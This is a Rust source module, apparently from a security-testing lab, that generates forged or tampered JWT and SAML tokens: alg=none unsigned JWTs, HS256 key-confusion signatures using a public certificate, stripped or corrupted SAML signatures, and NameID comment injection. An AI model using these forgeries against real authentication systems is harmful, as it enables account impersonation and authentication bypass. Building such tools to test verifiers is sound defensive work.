use base64::{
    Engine,
    engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD},
};
use ed25519_dalek::{Signer, SigningKey as EdSigningKey};
use rsa::{
    RsaPrivateKey,
    pkcs1::DecodeRsaPrivateKey,
    pkcs1v15::SigningKey as RsaSigner,
    pkcs8::DecodePrivateKey,
    signature::{RandomizedSigner, SignatureEncoding},
};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::Sha256;

use super::{dissect::hmac_sha256, pki::LabKey};
use crate::{Error, signing::SigningKey};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MutationMode {
    JwtResignKey,
    JwtAlgNone,
    JwtBreakSignature,
    JwtHs256Secret,
    JwtHs256KeyConfusion,
    SamlResignKey,
    SamlStripSignature,
    SamlBreakSignature,
    SamlNameIdComment,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct MutationRequest {
    pub mode: MutationMode,
    pub header_json: String,
    pub payload_text: String,
    pub hmac_secret: String,
}

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct MutationResult {
    pub output: String,
    pub base64_output: Option<String>,
    pub summary: String,
}

pub fn mutate(
    request: MutationRequest,
    env_key: Option<&SigningKey>,
    lab_key: Option<&LabKey>,
) -> Result<MutationResult, Error> {
    match request.mode {
        MutationMode::JwtResignKey
        | MutationMode::JwtAlgNone
        | MutationMode::JwtBreakSignature
        | MutationMode::JwtHs256Secret
        | MutationMode::JwtHs256KeyConfusion => mutate_jwt(request, env_key, lab_key),
        MutationMode::SamlResignKey
        | MutationMode::SamlStripSignature
        | MutationMode::SamlBreakSignature
        | MutationMode::SamlNameIdComment => mutate_saml(request, env_key, lab_key),
    }
}

fn mutate_jwt(
    request: MutationRequest,
    env_key: Option<&SigningKey>,
    lab_key: Option<&LabKey>,
) -> Result<MutationResult, Error> {
    let mut header: Value = if request.header_json.trim().is_empty() {
        serde_json::json!({"alg": "RS256", "typ": "JWT"})
    } else {
        serde_json::from_str(&request.header_json)
            .map_err(|e| Error::Validation(format!("Invalid JWT header JSON: {e}")))?
    };
    let claims: Value = serde_json::from_str(&request.payload_text)
        .map_err(|e| Error::Validation(format!("Invalid JWT claims JSON: {e}")))?;

    match request.mode {
        MutationMode::JwtAlgNone => {
            header["alg"] = Value::String("none".into());
            let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&header)?);
            let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&claims)?);
            Ok(MutationResult {
                output: format!("{h}.{p}."),
                base64_output: None,
                summary: "Forged unsigned JWT with alg=none".into(),
            })
        }
        MutationMode::JwtHs256Secret => {
            if request.hmac_secret.is_empty() {
                return Err(Error::Validation(
                    "HMAC secret is required for HS256".into(),
                ));
            }
            header["alg"] = Value::String("HS256".into());
            let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&header)?);
            let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&claims)?);
            let input = format!("{h}.{p}");
            let sig = hmac_sha256(request.hmac_secret.as_bytes(), input.as_bytes());
            Ok(MutationResult {
                output: format!("{input}.{}", URL_SAFE_NO_PAD.encode(sig)),
                base64_output: None,
                summary: "Signed JWT with HS256 shared secret".into(),
            })
        }
        MutationMode::JwtHs256KeyConfusion => {
            let cert_pem = lab_key
                .map(|k| k.certificate_pem.as_str())
                .or_else(|| env_key.map(|k| k.stored.certificate_pem.as_str()))
                .ok_or_else(|| {
                    Error::Validation("Select a key for HS256 key-confusion signing".into())
                })?;
            header["alg"] = Value::String("HS256".into());
            let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&header)?);
            let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&claims)?);
            let input = format!("{h}.{p}");
            let sig = hmac_sha256(cert_pem.as_bytes(), input.as_bytes());
            Ok(MutationResult {
                output: format!("{input}.{}", URL_SAFE_NO_PAD.encode(sig)),
                base64_output: None,
                summary: "Signed JWT with HS256 using public certificate PEM as HMAC key (key-confusion PoC)".into(),
            })
        }
        MutationMode::JwtResignKey | MutationMode::JwtBreakSignature => {
            let (mut token, label) = sign_jwt_with_key(&mut header, &claims, env_key, lab_key)?;
            if request.mode == MutationMode::JwtBreakSignature {
                token = corrupt_jwt_sig(&token);
                return Ok(MutationResult {
                    output: token,
                    base64_output: None,
                    summary: format!("Signed with {label}, then corrupted signature byte"),
                });
            }
            Ok(MutationResult {
                output: token,
                base64_output: None,
                summary: format!("Re-signed JWT with {label}"),
            })
        }
        _ => unreachable!(),
    }
}

fn sign_jwt_with_key(
    header: &mut Value,
    claims: &Value,
    env_key: Option<&SigningKey>,
    lab_key: Option<&LabKey>,
) -> Result<(String, String), Error> {
    if let Some(lab) = lab_key {
        if lab.algorithm == "EdDSA" {
            header["alg"] = Value::String("EdDSA".into());
            header["kid"] = Value::String(lab.id.clone());
            let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(header)?);
            let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(claims)?);
            let input = format!("{h}.{p}");
            let seed = parse_ed25519_seed(&lab.private_key_pem)?;
            let signer = EdSigningKey::from_bytes(&seed);
            let sig = signer.sign(input.as_bytes());
            return Ok((
                format!("{input}.{}", URL_SAFE_NO_PAD.encode(sig.to_bytes())),
                format!("Lab Key {} (EdDSA)", lab.label),
            ));
        }
        let priv_key = RsaPrivateKey::from_pkcs1_pem(&lab.private_key_pem)
            .or_else(|_| RsaPrivateKey::from_pkcs8_pem(&lab.private_key_pem))
            .map_err(|e| Error::Crypto(e.to_string()))?;
        header["alg"] = Value::String("RS256".into());
        header["kid"] = Value::String(lab.id.clone());
        let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(header)?);
        let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(claims)?);
        let input = format!("{h}.{p}");
        let sig = RsaSigner::<Sha256>::new(priv_key)
            .sign_with_rng(&mut rand::rngs::OsRng, input.as_bytes());
        return Ok((
            format!("{input}.{}", URL_SAFE_NO_PAD.encode(sig.to_bytes())),
            format!("Lab Key {} (RS256)", lab.label),
        ));
    }

    if let Some(key) = env_key {
        header["alg"] = Value::String("RS256".into());
        header["kid"] = Value::String(key.stored.kid.clone());
        let h = URL_SAFE_NO_PAD.encode(serde_json::to_vec(header)?);
        let p = URL_SAFE_NO_PAD.encode(serde_json::to_vec(claims)?);
        let input = format!("{h}.{p}");
        let sig = RsaSigner::<Sha256>::new((*key.private).clone())
            .sign_with_rng(&mut rand::rngs::OsRng, input.as_bytes());
        return Ok((
            format!("{input}.{}", URL_SAFE_NO_PAD.encode(sig.to_bytes())),
            format!("Env Key {} (RS256)", key.stored.kid),
        ));
    }

    Err(Error::Validation(
        "Select an environment signing key or Lab key to sign this JWT".into(),
    ))
}

fn corrupt_jwt_sig(token: &str) -> String {
    let mut parts: Vec<String> = token.split('.').map(str::to_owned).collect();
    if parts.len() == 3 && !parts[2].is_empty() {
        let first = parts[2].as_bytes()[0];
        let flipped = if first == b'A' { b'B' } else { b'A' };
        let mut bytes = parts[2].clone().into_bytes();
        bytes[0] = flipped;
        parts[2] = String::from_utf8(bytes).unwrap_or_default();
    }
    parts.join(".")
}

fn mutate_saml(
    request: MutationRequest,
    env_key: Option<&SigningKey>,
    lab_key: Option<&LabKey>,
) -> Result<MutationResult, Error> {
    let mut xml = request.payload_text.trim().to_owned();
    if !xml.starts_with('<') {
        return Err(Error::Validation("SAML mutation requires XML input".into()));
    }

    match request.mode {
        MutationMode::SamlStripSignature => {
            let stripped = strip_xml_signatures(&xml);
            let b64 = STANDARD.encode(stripped.as_bytes());
            Ok(MutationResult {
                output: stripped,
                base64_output: Some(b64),
                summary: "Stripped all <ds:Signature> blocks from SAML XML".into(),
            })
        }
        MutationMode::SamlBreakSignature => {
            let broken = corrupt_xml_signature(&xml)?;
            let b64 = STANDARD.encode(broken.as_bytes());
            Ok(MutationResult {
                output: broken,
                base64_output: Some(b64),
                summary: "Corrupted <ds:SignatureValue> byte in SAML XML".into(),
            })
        }
        MutationMode::SamlNameIdComment => {
            let injected = inject_nameid_comment(&xml)?;
            let b64 = STANDARD.encode(injected.as_bytes());
            Ok(MutationResult {
                output: injected,
                base64_output: Some(b64),
                summary: "Injected empty XML comment (<!---->) inside <NameID>".into(),
            })
        }
        MutationMode::SamlResignKey => {
            xml = strip_xml_signatures(&xml);
            let signing_key = resolve_saml_signing_key(env_key, lab_key)?;
            let signed = crate::saml::sign_xml(&xml, &signing_key)?;
            let b64 = STANDARD.encode(signed.as_bytes());
            Ok(MutationResult {
                output: signed,
                base64_output: Some(b64),
                summary: format!("Re-signed SAML XML with {}", signing_key.stored.kid),
            })
        }
        _ => unreachable!(),
    }
}

fn resolve_saml_signing_key(
    env_key: Option<&SigningKey>,
    lab_key: Option<&LabKey>,
) -> Result<SigningKey, Error> {
    if let Some(lab) = lab_key {
        if lab.algorithm != "RS256" {
            return Err(Error::Validation(
                "SAML XMLDSIG signing requires an RSA (RS256) key".into(),
            ));
        }
        return SigningKey::parse(crate::signing::StoredSigningKey {
            kid: lab.id.clone(),
            private_key_pem: lab.private_key_pem.clone(),
            certificate_pem: lab.certificate_pem.clone(),
            created_at: None,
            published_until: None,
        });
    }
    if let Some(env) = env_key {
        return SigningKey::parse(env.stored.clone());
    }
    Err(Error::Validation(
        "Select an RSA signing key to re-sign SAML XML".into(),
    ))
}

fn strip_xml_signatures(xml: &str) -> String {
    let re = regex::Regex::new(r"(?s)<(?:ds:)?Signature\b[^>]*>.*?</(?:ds:)?Signature>").unwrap();
    re.replace_all(xml, "").into_owned()
}

fn corrupt_xml_signature(xml: &str) -> Result<String, Error> {
    let re = regex::Regex::new(r"(?s)(<(?:ds:)?SignatureValue[^>]*>\s*)([A-Za-z0-9+/=]+)").unwrap();
    if !re.is_match(xml) {
        return Err(Error::Validation(
            "No <ds:SignatureValue> found in SAML XML".into(),
        ));
    }
    Ok(re
        .replace_all(xml, |caps: &regex::Captures<'_>| {
            let prefix = &caps[1];
            let mut val = caps[2].to_owned();
            if let Some(first) = val.as_bytes().first().copied() {
                let flipped = if first == b'A' { b'B' } else { b'A' };
                let mut bytes = val.into_bytes();
                bytes[0] = flipped;
                val = String::from_utf8(bytes).unwrap_or_default();
            }
            format!("{prefix}{val}")
        })
        .into_owned())
}

fn inject_nameid_comment(xml: &str) -> Result<String, Error> {
    let re = regex::Regex::new(
        r"(?s)(<(?:[A-Za-z0-9_-]+:)?NameID[^>]*>)([^<]+)(</(?:[A-Za-z0-9_-]+:)?NameID>)",
    )
    .unwrap();
    if !re.is_match(xml) {
        return Err(Error::Validation(
            "No <NameID> element found in SAML XML".into(),
        ));
    }
    Ok(re
        .replace(xml, |caps: &regex::Captures<'_>| {
            let text = &caps[2];
            let split = text.find('@').unwrap_or(text.len() / 2);
            format!(
                "{}{}<!---->{}{}",
                &caps[1],
                &text[..split],
                &text[split..],
                &caps[3]
            )
        })
        .into_owned())
}

fn parse_ed25519_seed(pem: &str) -> Result<[u8; 32], Error> {
    let (_, parsed) = x509_parser::pem::parse_x509_pem(pem.trim().as_bytes())
        .map_err(|e| Error::Crypto(e.to_string()))?;
    // RFC 8410 PKCS#8 (v1 & v2) wraps the 32-byte Ed25519 seed as OCTET STRING(OCTET STRING(32B)):
    // 0x04 0x22 0x04 0x20 <32 bytes>.
    const PREFIX: &[u8] = &[0x04, 0x22, 0x04, 0x20];
    if let Some(pos) = parsed
        .contents
        .windows(PREFIX.len())
        .position(|w| w == PREFIX)
        && parsed.contents.len() >= pos + PREFIX.len() + 32
    {
        let mut seed = [0u8; 32];
        seed.copy_from_slice(&parsed.contents[pos + PREFIX.len()..pos + PREFIX.len() + 32]);
        return Ok(seed);
    }
    Err(Error::Crypto(
        "Invalid Ed25519 PKCS#8 private key PEM".into(),
    ))
}
